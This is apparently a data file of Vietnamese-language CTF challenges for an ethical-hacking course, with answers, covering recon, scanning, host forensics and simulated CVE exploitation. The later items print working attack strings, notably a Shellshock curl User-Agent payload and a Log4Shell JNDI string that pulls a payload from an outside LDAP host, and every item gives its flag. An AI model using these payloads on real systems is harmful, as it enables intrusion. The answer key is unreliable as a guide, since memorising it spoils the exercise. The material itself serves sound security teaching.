/* CTF khóa Ethical Hacking: bài nhẹ phần Recon (footprinting) và Scan, dạng phân tích "hiện vật" mô phỏng (kết quả dig, whois,
   nmap, tcpdump, header email...). Học viên không cần và không được quét hệ thống thật.
   Tên miền và IP dùng dải dành cho tài liệu: *.example, 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24, 10.0.0.0/8.
   Trường: id (không đổi sau khi đã có người giải), cat ('recon' | 'scan'), lv (1 Dễ, 2 Trung bình, 3 Khó), pts, t (tên),
   d (đề, cho phép HTML), puz (hiện vật, giữ nguyên xuống dòng), h (gợi ý, mở dần), f (flag, chữ thường).
   Thêm bài mới ở cuối danh sách rồi deploy lại. */
const LIST = [
  // ---------- Recon ----------
  { id: 'r1', cat: 'recon', lv: 1, pts: 50, t: 'Ai nhận thư?',
    d: 'Bạn tra bản ghi MX của tên miền mục tiêu. Máy chủ mail nào được ưu tiên nhận thư đầu tiên? Ghi phần tên máy trước dấu chấm đầu tiên, dạng <code>EDU{ten_may}</code>.',
    puz: `$ dig edu-lab.example MX +short
20 backup-mx.edu-lab.example.
10 mx2.edu-lab.example.
5 mx-primary.edu-lab.example.
30 mx.mailrelay.example.`,
    h: ['Bản ghi MX gồm hai phần: số preference rồi tới tên máy chủ mail.', 'Số preference NHỎ hơn thì được ưu tiên trước.', 'Preference nhỏ nhất là 5. Lấy phần tên trước dấu chấm đầu tiên.'],
    f: 'edu{mx-primary}' },
  { id: 'r2', cat: 'recon', lv: 1, pts: 50, t: 'Whois kể chuyện',
    d: 'Kết quả whois dưới đây cho biết tên miền được đăng ký lần đầu vào năm nào? Dạng <code>EDU{nam}</code>.',
    puz: `Domain Name: EDU-LAB.EXAMPLE
Registrar: Example Registrar, Inc.
Updated Date: 2024-11-02T08:15:44Z
Creation Date: 2016-03-14T02:41:09Z
Registry Expiry Date: 2027-03-14T02:41:09Z
Name Server: NS1.DNSHOST.EXAMPLE
Name Server: NS2.DNSHOST.EXAMPLE
Registrant Organization: REDACTED FOR PRIVACY`,
    h: ['Whois có nhiều mốc thời gian: cập nhật, tạo, hết hạn.', 'Ngày đăng ký lần đầu nằm ở trường Creation Date.', 'Chỉ lấy 4 chữ số năm.'],
    f: 'edu{2016}' },
  { id: 'r3', cat: 'recon', lv: 1, pts: 50, t: 'robots.txt nói nhiều',
    d: 'File <code>robots.txt</code> chỉ để dặn bot tìm kiếm, nhưng lại vô tình liệt kê đường dẫn nhạy cảm. Thư mục nào chứa bản sao lưu? Dạng <code>EDU{ten_thu_muc}</code>.',
    puz: `User-agent: *
Disallow: /cart/
Disallow: /search?
Disallow: /admin/
# tạm ẩn bản sao lưu trước khi chuyển máy chủ
Disallow: /bk_2024_q3/
Allow: /assets/
Sitemap: https://www.edu-lab.example/sitemap.xml`,
    h: ['Dòng bắt đầu bằng # là chú thích do người quản trị viết.', 'Đọc chú thích rồi nhìn dòng Disallow ngay bên dưới nó.', 'Bỏ dấu / ở hai đầu tên thư mục.'],
    f: 'edu{bk_2024_q3}' },
  { id: 'r4', cat: 'recon', lv: 2, pts: 100, t: 'Zone transfer lộ hàng',
    d: 'Máy chủ DNS cấu hình sai cho phép zone transfer (AXFR) với bất kỳ ai. Trong toàn bộ bản ghi bị lộ có một ghi chú của đội phát triển chứa flag.',
    puz: `$ dig axfr edu-lab.example @ns1.edu-lab.example
edu-lab.example.        3600 IN SOA  ns1.edu-lab.example. hostmaster.edu-lab.example. 2024110201 7200 3600 1209600 3600
edu-lab.example.        3600 IN NS   ns1.edu-lab.example.
edu-lab.example.        3600 IN MX   10 mail.edu-lab.example.
www.edu-lab.example.    3600 IN A    203.0.113.10
mail.edu-lab.example.   3600 IN A    203.0.113.25
vpn.edu-lab.example.    3600 IN A    203.0.113.40
intranet.edu-lab.example. 3600 IN A  10.10.5.20
jenkins.edu-lab.example. 3600 IN A   10.10.5.31
shop.edu-lab.example.   3600 IN CNAME www.edu-lab.example.
dev-notes.edu-lab.example. 3600 IN TXT "RURVe3pvbmVfdHJhbnNmZXJfbGVha30="
edu-lab.example.        3600 IN SOA  ns1.edu-lab.example. hostmaster.edu-lab.example. 2024110201 7200 3600 1209600 3600`,
    h: ['AXFR trả về mọi bản ghi của zone, kể cả tên máy nội bộ như intranet, jenkins.', 'Flag không nằm ở bản ghi A hay CNAME. Hãy tìm bản ghi TXT.', 'Chuỗi kết thúc bằng dấu = thường là Base64: <code>echo CHUỖI | base64 -d</code>.'],
    f: 'edu{zone_transfer_leak}' },
  { id: 'r5', cat: 'recon', lv: 2, pts: 100, t: 'Metadata phản chủ',
    d: 'Bạn tải tờ rơi PDF công khai trên trang của công ty rồi xem metadata. Tài khoản Windows của người sửa file lần cuối là gì? Dạng <code>EDU{tai_khoan}</code>.',
    puz: `$ exiftool brochure-2025.pdf
File Name                       : brochure-2025.pdf
File Size                       : 1.8 MB
PDF Version                     : 1.7
Page Count                      : 4
Title                           : Giải pháp an ninh cho doanh nghiệp
Author                          : Phong Marketing
Creator                         : Microsoft Word for Microsoft 365
Producer                        : Microsoft Word for Microsoft 365
Create Date                     : 2025:01:06 09:12:40+07:00
Modify Date                     : 2025:01:08 16:47:02+07:00
Last Modified By                : tranhq
Company                         : EDU Lab JSC`,
    h: ['Trường Author thường được đặt tên chung, không phải tài khoản cá nhân.', 'Tìm trường ghi người chỉnh sửa gần nhất.', 'Trường Last Modified By lộ tên đăng nhập, rất hữu ích để đoán định dạng tài khoản nội bộ.'],
    f: 'edu{tranhq}' },
  { id: 'r6', cat: 'recon', lv: 3, pts: 150, t: 'Lần theo email',
    d: 'Một email lừa đảo gửi tới phòng kế toán. Từ header, xác định địa chỉ IP của máy đã gửi thư ban đầu. Dạng <code>EDU{ip}</code>.',
    puz: `Received: from mx-primary.edu-lab.example (10.10.1.5) by exch01.edu-lab.local (10.10.1.20)
        with Microsoft SMTP Server; Mon, 10 Feb 2025 09:21:14 +0700
Received: from smtp-out.freemail.example (192.0.2.77) by mx-primary.edu-lab.example (203.0.113.25)
        with ESMTPS id 4f2a91; Mon, 10 Feb 2025 09:21:12 +0700
Received: from [198.51.100.23] (helo=PC-KETOAN) by smtp-out.freemail.example (192.0.2.77)
        with ESMTPSA id 88c1e0; Mon, 10 Feb 2025 02:21:09 +0000
From: "Phong Ke Toan" <ketoan.edu-lab@freemail.example>
To: accounting@edu-lab.example
Subject: Hoa don thang 2 can thanh toan gap
Date: Mon, 10 Feb 2025 09:21:05 +0700`,
    h: ['Mỗi máy chủ chuyển tiếp thêm một dòng Received lên TRÊN CÙNG. Vì vậy đọc từ dưới lên là đi theo đường thư.', 'Dòng Received dưới cùng ghi lại máy đầu tiên giao thư cho hệ thống mail.', 'Trong dòng đó, IP sau chữ "from" là máy gửi; IP sau chữ "by" là máy chủ nhận.'],
    f: 'edu{198.51.100.23}' },

  // ---------- Scan ----------
  { id: 's1', cat: 'scan', lv: 1, pts: 50, t: 'Đếm cổng mở',
    d: 'Kết quả Nmap dưới đây có bao nhiêu cổng ở trạng thái <b>open</b>? Dạng <code>EDU{so}</code>.',
    puz: `$ nmap -p 21,22,23,25,80,110,443,3306,3389,8080 10.0.20.15
PORT     STATE    SERVICE
21/tcp   closed   ftp
22/tcp   open     ssh
23/tcp   filtered telnet
25/tcp   closed   smtp
80/tcp   open     http
110/tcp  closed   pop3
443/tcp  open     https
3306/tcp filtered mysql
3389/tcp closed   ms-wbt-server
8080/tcp open     http-proxy`,
    h: ['Nmap có các trạng thái open, closed, filtered.', 'Chỉ đếm dòng có chữ open, không tính filtered.', 'Các cổng open: 22, 80, 443 và một cổng nữa ở cuối danh sách.'],
    f: 'edu{4}' },
  { id: 's2', cat: 'scan', lv: 1, pts: 50, t: 'Cây thông Noel',
    d: 'IDS ghi nhận hàng loạt gói TCP gửi tới nhiều cổng, mỗi gói bật cùng lúc ba cờ FIN, PSH và URG. Đây là kiểu quét nào của Nmap? Một từ, chữ thường, dạng <code>EDU{ten}</code>.',
    puz: `09:14:02.118 IP 198.51.100.44.51234 > 10.0.20.15.22: Flags [FPU], seq 0, win 1024, urg 0, length 0
09:14:02.118 IP 198.51.100.44.51234 > 10.0.20.15.80: Flags [FPU], seq 0, win 1024, urg 0, length 0
09:14:02.119 IP 198.51.100.44.51234 > 10.0.20.15.443: Flags [FPU], seq 0, win 1024, urg 0, length 0
09:14:02.119 IP 10.0.20.15.80 > 198.51.100.44.51234: Flags [R.], seq 0, ack 1, win 0, length 0`,
    h: ['Trong tcpdump, F = FIN, P = PSH, U = URG.', 'Gói bật nhiều cờ cùng lúc trông "sáng đèn" như cây thông.', 'Nmap gọi kiểu này bằng tùy chọn -sX.'],
    f: 'edu{xmas}' },
  { id: 's3', cat: 'scan', lv: 2, pts: 100, t: 'TTL tố cáo hệ điều hành',
    d: 'Ping ba máy trong mạng 10.0.20.0/24, mỗi máy cách bạn một router. Máy nào nhiều khả năng chạy Windows? Dạng <code>EDU{ip}</code>.',
    puz: `$ ping -c1 10.0.20.1
64 bytes from 10.0.20.1: icmp_seq=1 ttl=255 time=0.61 ms
$ ping -c1 10.0.20.5
64 bytes from 10.0.20.5: icmp_seq=1 ttl=63 time=1.02 ms
$ ping -c1 10.0.20.9
64 bytes from 10.0.20.9: icmp_seq=1 ttl=127 time=1.13 ms`,
    h: ['TTL ban đầu thường gặp: Linux 64, Windows 128, nhiều thiết bị mạng 255.', 'Mỗi router đi qua làm TTL giảm 1.', 'TTL 127 = 128 − 1 (qua một router).'],
    f: 'edu{10.0.20.9}' },
  { id: 's4', cat: 'scan', lv: 2, pts: 100, t: 'Phiên bản lộ diện',
    d: 'Quét dò phiên bản cho thấy một dịch vụ web Java đã lỗi thời. Phiên bản của nó là gì? Chỉ ghi số phiên bản, dạng <code>EDU{x.y.z}</code>.',
    puz: `$ nmap -sV -p 22,80,8080 10.0.20.15
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.24.0 (Ubuntu)
8080/tcp open  http    Apache Tomcat 9.0.31
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel`,
    h: ['Tùy chọn -sV in thêm cột VERSION.', 'Apache Tomcat là máy chủ ứng dụng Java.', 'Lấy số phiên bản ở dòng cổng 8080.'],
    f: 'edu{9.0.31}' },
  { id: 's5', cat: 'scan', lv: 2, pts: 100, t: 'Bắt tay nửa vời',
    d: 'Đây là lưu lượng của một lần SYN scan (half-open). Những cổng nào đang mở? Ghi theo thứ tự tăng dần, nối bằng dấu gạch dưới, dạng <code>EDU{a_b}</code>.',
    puz: `10:02:11.001 IP 10.0.9.50.40001 > 10.0.20.30.21:   Flags [S],  seq 1000
10:02:11.002 IP 10.0.20.30.21 > 10.0.9.50.40001:   Flags [R.], ack 1001
10:02:11.003 IP 10.0.9.50.40001 > 10.0.20.30.22:   Flags [S],  seq 1000
10:02:11.004 IP 10.0.20.30.22 > 10.0.9.50.40001:   Flags [S.], seq 7731, ack 1001
10:02:11.004 IP 10.0.9.50.40001 > 10.0.20.30.22:   Flags [R],  seq 1001
10:02:11.005 IP 10.0.9.50.40001 > 10.0.20.30.80:   Flags [S],  seq 1000
10:02:11.006 IP 10.0.20.30.80 > 10.0.9.50.40001:   Flags [R.], ack 1001
10:02:11.007 IP 10.0.9.50.40001 > 10.0.20.30.443:  Flags [S],  seq 1000
10:02:11.008 IP 10.0.20.30.443 > 10.0.9.50.40001:  Flags [S.], seq 9120, ack 1001
10:02:11.008 IP 10.0.9.50.40001 > 10.0.20.30.443:  Flags [R],  seq 1001
10:02:11.009 IP 10.0.9.50.40001 > 10.0.20.30.3306: Flags [S],  seq 1000
10:02:11.010 IP 10.0.20.30.3306 > 10.0.9.50.40001: Flags [R.], ack 1001`,
    h: ['[S] là SYN, [S.] là SYN/ACK, [R.] là RST/ACK.', 'Cổng mở trả SYN/ACK; cổng đóng trả RST. Máy quét gửi RST ngay sau SYN/ACK nên kết nối không hoàn tất.', 'Có hai cổng trả [S.].'],
    f: 'edu{22_443}' },
  { id: 's6', cat: 'scan', lv: 3, pts: 150, t: 'Firewall nói gì?',
    d: 'ACK scan không cho biết cổng mở hay đóng, nhưng cho biết firewall có lọc hay không. Cổng nào firewall cho gói đi qua? Ghi tăng dần, nối bằng dấu gạch dưới, dạng <code>EDU{a_b}</code>.',
    puz: `$ nmap -sA -p 21,22,25,80,443,3389 203.0.113.60
PORT     STATE      SERVICE
21/tcp   filtered   ftp
22/tcp   filtered   ssh
25/tcp   filtered   smtp
80/tcp   unfiltered http
443/tcp  unfiltered https
3389/tcp filtered   ms-wbt-server`,
    h: ['ACK scan gửi gói chỉ có cờ ACK. Nếu nhận lại RST thì gói đã tới được máy đích.', 'Nmap ghi "unfiltered" khi nhận RST, "filtered" khi không có phản hồi hoặc nhận ICMP bị chặn.', 'Chọn các dòng unfiltered.'],
    f: 'edu{80_443}' },
  { id: 's7', cat: 'scan', lv: 3, pts: 150, t: 'Zombie không biết nói dối',
    d: 'Trong idle scan, kẻ quét đọc IP ID của máy "zombie" trước và sau khi gửi SYN giả mạo (mang IP của zombie) tới từng cổng đích. Dựa vào bảng dưới, cổng nào của máy đích đang mở? Ghi tăng dần, nối bằng dấu gạch dưới, dạng <code>EDU{a_b}</code>.',
    puz: `Cổng đích | IP ID của zombie trước | IP ID của zombie sau
21        | 4510                   | 4511
80        | 4511                   | 4513
139       | 4513                   | 4514
445       | 4514                   | 4516
3389      | 4516                   | 4517`,
    h: ['Zombie có IP ID tăng 1 sau mỗi gói nó gửi ra. Lần thăm dò "sau" luôn làm tăng thêm 1.', 'Nếu cổng đích mở, máy đích gửi SYN/ACK cho zombie, zombie đáp lại RST, nên IP ID tăng thêm 1 nữa.', 'Cổng mở là cổng có IP ID tăng 2; tăng 1 là cổng đóng hoặc bị lọc.'],
    f: 'edu{80_445}' },

  // ---------- Host Exploitation: đọc dấu vết để nhận diện kỹ thuật và điểm yếu ----------
  { id: 'y1', cat: 'sys', lv: 1, pts: 50, t: 'Tiền tố của hash',
    d: 'Đây là một dòng trong <code>/etc/shadow</code> lấy từ máy lab. Mật khẩu được băm bằng thuật toán nào? Viết liền, chữ thường, dạng <code>EDU{thuat_toan}</code>.',
    puz: `analyst:$6$Qw3rTy8z$Lr0yX1mP9vH2cK7dN4sB6eF8gJ0aU5tW3qZ1xC9oV2nM4bR6yT8uI0pA3sD5fG7hJ9kL1zX3cV5bN7mQ2wE4.:19850:0:99999:7:::`,
    h: ['Trường thứ hai (giữa dấu : đầu tiên và thứ hai) có dạng $id$salt$hash.', 'Bảng id thường gặp: $1$ MD5, $5$ SHA-256, $6$ SHA-512, $y$ yescrypt.', 'id ở đây là 6.'],
    f: 'edu{sha512}' },
  { id: 'y2', cat: 'sys', lv: 1, pts: 50, t: 'Mỗi người thử một lần',
    d: 'Log bảo mật của domain controller ghi nhận các sự kiện đăng nhập thất bại dưới đây. Đây là kiểu tấn công mật khẩu nào? Hai từ tiếng Anh, chữ thường, nối bằng dấu gạch dưới, dạng <code>EDU{xxx_yyy}</code>.',
    puz: `Time      EventID  TargetUserName  IpAddress       FailureReason
08:02:11  4625     nguyen.an       203.0.113.88    Unknown user name or bad password
08:02:12  4625     tran.binh       203.0.113.88    Unknown user name or bad password
08:02:12  4625     le.chi          203.0.113.88    Unknown user name or bad password
08:02:13  4625     pham.dung       203.0.113.88    Unknown user name or bad password
08:02:13  4625     hoang.em        203.0.113.88    Unknown user name or bad password
... (412 tài khoản khác, mỗi tài khoản đúng 1 lần, cùng IP)
08:02:41  4624     vo.giang        203.0.113.88    (đăng nhập thành công)`,
    h: ['Event ID 4625 là đăng nhập thất bại, 4624 là thành công.', 'Brute force thử nhiều mật khẩu cho MỘT tài khoản. Ở đây mỗi tài khoản chỉ bị thử một lần.', 'Kẻ tấn công thử một mật khẩu phổ biến trên rất nhiều tài khoản để né ngưỡng khóa tài khoản.'],
    f: 'edu{password_spraying}' },
  { id: 'y3', cat: 'sys', lv: 2, pts: 100, t: 'SUID lạc loài',
    d: 'Khi rà soát leo thang đặc quyền trên máy Linux, bạn liệt kê các file có bit SUID. Một chương trình không nên có SUID vì có thể bị lạm dụng để chạy lệnh với quyền root. Đó là chương trình nào? Dạng <code>EDU{ten}</code>.',
    puz: `$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/su
/usr/bin/mount
/usr/bin/umount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/find
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper`,
    h: ['Phần lớn file trong danh sách cần SUID để người dùng thường đổi mật khẩu, mount, chuyển user...', 'Tìm chương trình tiện ích bình thường không cần quyền root để làm việc của nó.', 'Dự án GTFOBins liệt kê các binary nguy hiểm khi có SUID; một lệnh dùng để tìm file nằm trong đó.'],
    f: 'edu{find}' },
  { id: 'y4', cat: 'sys', lv: 2, pts: 100, t: 'sudo cấu hình hớ',
    d: 'Người dùng <code>webdev</code> được cấp quyền sudo như bên dưới. Chương trình nào cho phép chạy với quyền root mà không cần mật khẩu, và vì là trình soạn thảo có thể gọi shell nên thực chất trao toàn quyền root? Dạng <code>EDU{ten}</code>.',
    puz: `$ sudo -l
Matching Defaults entries for webdev on web01:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User webdev may run the following commands on web01:
    (root) /usr/bin/systemctl restart nginx
    (root) NOPASSWD: /usr/bin/vim /etc/nginx/nginx.conf
    (root) /usr/bin/tail -f /var/log/nginx/error.log`,
    h: ['Chú ý dòng có NOPASSWD.', 'Trình soạn thảo chạy bằng root thì mọi lệnh gọi từ bên trong nó cũng chạy bằng root.', 'Cách sửa đúng: dùng sudoedit thay vì cấp sudo cho trình soạn thảo.'],
    f: 'edu{vim}' },
  { id: 'y5', cat: 'sys', lv: 2, pts: 100, t: 'Bám trụ qua Run key',
    d: 'Máy trạm Windows bị nghi nhiễm mã độc. Khóa registry dưới đây chạy chương trình mỗi khi người dùng đăng nhập. Tên file thực thi đáng ngờ là gì? Dạng <code>EDU{ten_file}</code>.',
    puz: `C:\\> reg query HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run

HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
    OneDrive         REG_SZ    "C:\\Users\\lan\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe" /background
    Teams            REG_SZ    "C:\\Users\\lan\\AppData\\Local\\Microsoft\\Teams\\Update.exe" --processStart "Teams.exe"
    WindowsUpdateSvc REG_SZ    "C:\\Users\\Public\\Libraries\\svch0st.exe" -k netsvcs
    Zoom             REG_SZ    "C:\\Users\\lan\\AppData\\Roaming\\Zoom\\bin\\Zoom.exe" --autostart`,
    h: ['Run key là vị trí bám trụ (persistence) phổ biến: chương trình tự chạy khi đăng nhập.', 'Chương trình hợp lệ hiếm khi nằm ở C:\\Users\\Public. Tên mục giả danh dịch vụ hệ thống cũng là dấu hiệu.', 'Đọc kỹ tên file: chữ số 0 đứng thay chữ o trong svchost.'],
    f: 'edu{svch0st.exe}' },
  { id: 'y6', cat: 'sys', lv: 3, pts: 150, t: 'Ai xóa dấu vết?',
    d: 'Sau sự cố, nhật ký Security trên máy chủ gần như trống. Một sự kiện còn sót lại cho biết log đã bị xóa. Tài khoản nào đã xóa log? Dạng <code>EDU{tai_khoan}</code>.',
    puz: `Log Name:  Security
TimeCreated  EventID  Task                       Detail
02:14:05     4624     Logon                      TargetUserName=it-temp  LogonType=10  IpAddress=198.51.100.61
02:14:06     4672     Special Logon              SubjectUserName=it-temp  (gán đặc quyền quản trị)
02:31:52     1102     Log clear                  The audit log was cleared.
                                                 Subject: Account Name=it-temp  Account Domain=CORP  Logon ID=0x3E7A21
02:31:53     4624     Logon                      TargetUserName=svc-backup  LogonType=5`,
    h: ['Mỗi Event ID có ý nghĩa riêng: 4624 đăng nhập, 4672 đăng nhập có đặc quyền, 1102 nhật ký audit bị xóa.', 'Xem phần Subject của sự kiện 1102.', 'LogonType=10 là đăng nhập RDP từ xa; nên đối chiếu IP đó trong log firewall.'],
    f: 'edu{it-temp}' },
  { id: 'y7', cat: 'sys', lv: 3, pts: 150, t: 'Luồng dữ liệu ẩn',
    d: 'Trên ổ NTFS, một file văn bản trông vô hại nhưng có gắn thêm luồng dữ liệu thay thế (Alternate Data Stream) để giấu nội dung. Tên luồng bị giấu là gì? Dạng <code>EDU{ten_luong}</code>.',
    puz: `C:\\Shared\\Reports> dir /r
 Volume in drive C has no label.
 Directory of C:\\Shared\\Reports

05/02/2025  09:12 AM            24,516 q1-summary.docx
05/02/2025  09:12 AM                 0 q1-summary.docx:Zone.Identifier:$DATA
05/02/2025  10:40 AM             1,204 notes.txt
                                48,640 notes.txt:payload.ps1:$DATA
05/02/2025  11:03 AM            88,102 budget.xlsx
               3 File(s)        113,822 bytes`,
    h: ['Lệnh dir /r liệt kê cả các luồng dữ liệu, dạng tênfile:tênluồng:$DATA.', 'Zone.Identifier là luồng hợp lệ Windows gắn cho file tải từ Internet (Mark of the Web).', 'File notes.txt chỉ 1 KB nhưng gắn một luồng gần 48 KB với phần mở rộng của script PowerShell.'],
    f: 'edu{payload.ps1}' },
  { id: 'y8', cat: 'sys', lv: 3, pts: 150, t: 'Dấu thời gian bị sửa',
    d: 'Kẻ tấn công thường sửa dấu thời gian (timestomping) để file độc trông như có từ lâu. Công cụ thường chỉ sửa được <code>$STANDARD_INFORMATION</code>, còn <code>$FILE_NAME</code> trong MFT vẫn giữ thời điểm thật. File nào đã bị sửa dấu thời gian? Dạng <code>EDU{ten_file}</code>.',
    puz: `File                       $SI Created           $FN Created
C:\\Windows\\System32\\
  kernel32.dll             2024-09-11 03:22:10   2024-09-11 03:22:10
  netapi32.dll             2024-09-11 03:22:14   2024-09-11 03:22:14
  wbemcomn.dll             2024-09-11 03:22:31   2024-09-11 03:22:31
  winhttpx.dll             2019-03-19 04:45:00   2025-02-04 23:51:17
  cryptsp.dll              2024-09-11 03:21:58   2024-09-11 03:21:58`,
    h: ['So sánh hai cột thời gian của từng file.', 'Với file bình thường, $SI và $FN Created thường trùng nhau.', 'Tìm file có $SI cũ hơn rất nhiều so với $FN; tên file cũng giả gần giống thư viện hệ thống winhttp.dll.'],
    f: 'edu{winhttpx.dll}' },

  // ---------- Host Exploitation nâng cao: khai thác CVE từng bước trên terminal giả lập ----------
  // Đây là máy lab mô phỏng, mọi IP/máy chủ là giả. Học viên gõ (hoặc bấm nút ở phần "Cách làm")
  // từng lệnh theo thứ tự để thấy quá trình khai thác và lấy cờ. Không quét/khai thác hệ thống thật.
  { id: 'y9', cat: 'sys', lv: 1, pts: 50, t: 'Phiên bản biết nói',
    d: 'Quét dịch vụ phát hiện một phiên bản FTP nổi tiếng từng bị cài cửa hậu. Hãy tra <b>số hiệu CVE</b> của lỗ hổng cửa hậu trong phiên bản đó. Dạng <code>EDU{cve-xxxx-xxxx}</code> (viết thường).',
    puz: `$ nmap -sV -p 21 10.0.20.40
Starting Nmap 7.94 ( https://nmap.org )
Nmap scan report for 10.0.20.40
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
$ searchsploit vsftpd 2.3.4
--------------------------------------------- ----------------------------
 Exploit Title                               |  Path
--------------------------------------------- ----------------------------
 vsftpd 2.3.4 - Backdoor Command Execution   |  unix/remote/49757.py
--------------------------------------------- ----------------------------`,
    h: ['vsftpd 2.3.4 bản phát hành chính thức từng bị chèn cửa hậu: gõ ":)" ở tên đăng nhập sẽ mở shell ở cổng 6200.', 'Đây là sự cố nổi tiếng năm 2011.', 'Số hiệu là CVE-2011-2523.'],
    f: 'edu{cve-2011-2523}' },

  { id: 'y10', cat: 'sys', lv: 2, pts: 100, t: 'PwnKit – leo quyền qua pkexec (CVE-2021-4034)',
    d: 'Bạn đang là người dùng thường trên máy Linux. Lợi dụng lỗ hổng <b>PwnKit</b> trong <code>pkexec</code> để lấy quyền root rồi đọc cờ ở <code>/root/flag.txt</code>. Dạng <code>EDU{...}</code>.',
    puz: `$ whoami
analyst
$ pkexec --version
pkexec version 0.105
$ ./pwnkit
[+] CVE-2021-4034 PwnKit - leo thang dac quyen qua pkexec
[+] /usr/bin/pkexec co bit SUID root (-rwsr-xr-x), phien ban 0.105 < 0.120 => khai thac duoc
[+] Nap bien moi truong doc hai roi goi pkexec...
[+] Thanh cong! Shell quyen root da mo.
$ id
uid=0(root) gid=0(root) groups=0(root)
$ cat /root/flag.txt
EDU{pwnkit_pkexec_suid_root}`,
    h: ['pkexec là chương trình SUID root; bản dính lỗi cho phép ép nó chạy mã của bạn với quyền root.', 'Kiểm tra phiên bản bằng pkexec --version, rồi chạy mã khai thác ./pwnkit có sẵn.', 'Sau khi thành root, cat /root/flag.txt.'],
    f: 'edu{pwnkit_pkexec_suid_root}' },

  { id: 'y11', cat: 'sys', lv: 2, pts: 100, t: 'Dirty Pipe – ghi đè file chỉ-đọc (CVE-2022-0847)',
    d: 'Nhân Linux trong khoảng 5.8–5.16 dính lỗi <b>Dirty Pipe</b>: ghi đè được cả file chỉ-đọc qua đường ống (pipe). Hãy khai thác để lên root và đọc cờ <code>/root/flag.txt</code>. Dạng <code>EDU{...}</code>.',
    puz: `$ uname -r
5.10.92-generic
$ whoami
student
$ ./dirtypipe
[+] CVE-2022-0847 Dirty Pipe - ghi de file chi-doc qua pipe
[+] Kernel 5.10.92 thuoc khoang dinh loi 5.8-5.16
[+] Ghi de tam dong root trong /etc/passwd de bo mat khau...
[+] Chuyen sang quyen root va khoi phuc /etc/passwd.
[+] Da co shell root.
$ id
uid=0(root) gid=0(root) groups=0(root)
$ cat /root/flag.txt
EDU{dirty_pipe_cve_2022_0847}`,
    h: ['Trước tiên xem phiên bản nhân: uname -r. Nằm trong 5.8–5.16 là có khả năng dính.', 'Chạy mã khai thác ./dirtypipe; nó ghi đè /etc/passwd rồi trả lại shell root.', 'id để xác nhận uid=0, rồi đọc /root/flag.txt.'],
    f: 'edu{dirty_pipe_cve_2022_0847}' },

  { id: 'y12', cat: 'sys', lv: 2, pts: 100, t: 'Shellshock – RCE qua CGI (CVE-2014-6271)',
    d: 'Máy chủ web chạy một script CGI bằng bash. Lỗi <b>Shellshock</b> cho phép nhét lệnh vào biến môi trường (ví dụ header <code>User-Agent</code>) để thực thi từ xa. Hãy đọc cờ ở <code>/var/www/flag</code>. Dạng <code>EDU{...}</code>.',
    puz: `$ nmap -sV -p 80 10.0.20.45
Starting Nmap 7.94 ( https://nmap.org )
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))  /cgi-bin/status chay bang bash
$ curl -s -A "() { :;}; echo; /bin/cat /var/www/flag" http://10.0.20.45/cgi-bin/status
EDU{shellshock_bash_env_cgi_rce}`,
    h: ['Trang /cgi-bin/status được xử lý bằng bash, nên nó kế thừa biến môi trường của request.', 'Payload có dạng một định nghĩa hàm rỗng "() { :;};" rồi tới lệnh muốn chạy.', 'Gửi payload qua User-Agent bằng cờ -A của curl để cat /var/www/flag.'],
    f: 'edu{shellshock_bash_env_cgi_rce}' },

  { id: 'y13', cat: 'sys', lv: 2, pts: 100, t: 'Log4Shell – JNDI injection (CVE-2021-44228)',
    d: 'Ứng dụng Java ghi log tham số truy vấn bằng <code>log4j 2.14.1</code>, dính lỗi <b>Log4Shell</b>. Chèn chuỗi JNDI để ép máy chủ gọi ra máy LDAP của bạn rồi chạy mã. Cờ nằm trong kết quả lệnh. Dạng <code>EDU{...}</code>.',
    puz: `$ curl -s -I http://10.0.20.48:8080/
HTTP/1.1 200 OK
Server: Apache-Coyote/1.1
X-Application: search-api (Spring Boot, log4j 2.14.1)
$ curl -s "http://10.0.20.48:8080/search?q=\${jndi:ldap://10.0.20.200:1389/exploit}"
{"status":"ok","note":"query logged"}
[ldap] 10.0.20.48 ket noi toi ldap://10.0.20.200:1389/exploit
[stage] tai va chay payload tren 10.0.20.48 ...
[rce] id -> uid=0(root) gid=0(root)
[rce] cat /opt/app/flag.txt -> EDU{log4shell_jndi_ldap_cve_2021_44228}`,
    h: ['Chuỗi khai thác có dạng ${jndi:ldap://MÁY-CỦA-BẠN/payload}.', 'log4j thấy chuỗi đó trong tham số sẽ tự kết nối ra ngoài để tải "payload".', 'Gửi qua tham số q của /search; kết quả lệnh chạy trên máy nạn nhân (gồm cờ) sẽ hiện ra.'],
    f: 'edu{log4shell_jndi_ldap_cve_2021_44228}' },

  { id: 'y14', cat: 'sys', lv: 3, pts: 150, t: 'Baron Samedit – tràn heap trong sudo (CVE-2021-3156)',
    d: 'Phiên bản <code>sudo</code> cũ dính lỗi tràn heap <b>Baron Samedit</b>, cho phép người dùng thường chạy lệnh với quyền root dù không có trong sudoers. Khai thác để đọc cờ <code>/root/flag.txt</code>. Dạng <code>EDU{...}</code>.',
    puz: `$ sudo --version
Sudo version 1.8.31
Sudoers policy plugin version 1.8.31
$ ./baron-samedit
[+] CVE-2021-3156 "Baron Samedit" - tran heap trong sudo < 1.9.5p2
[+] sudo 1.8.31 dinh loi (thu "sudoedit -s '\\' AAAA..." thay sudo bi crash)
[+] Canh le heap, ghi de cau truc dich vu, chay lenh quyen root...
[+] Thanh cong! Shell root.
$ id
uid=0(root) gid=0(root) groups=0(root)
$ cat /root/flag.txt
EDU{baron_samedit_sudo_cve_2021_3156}`,
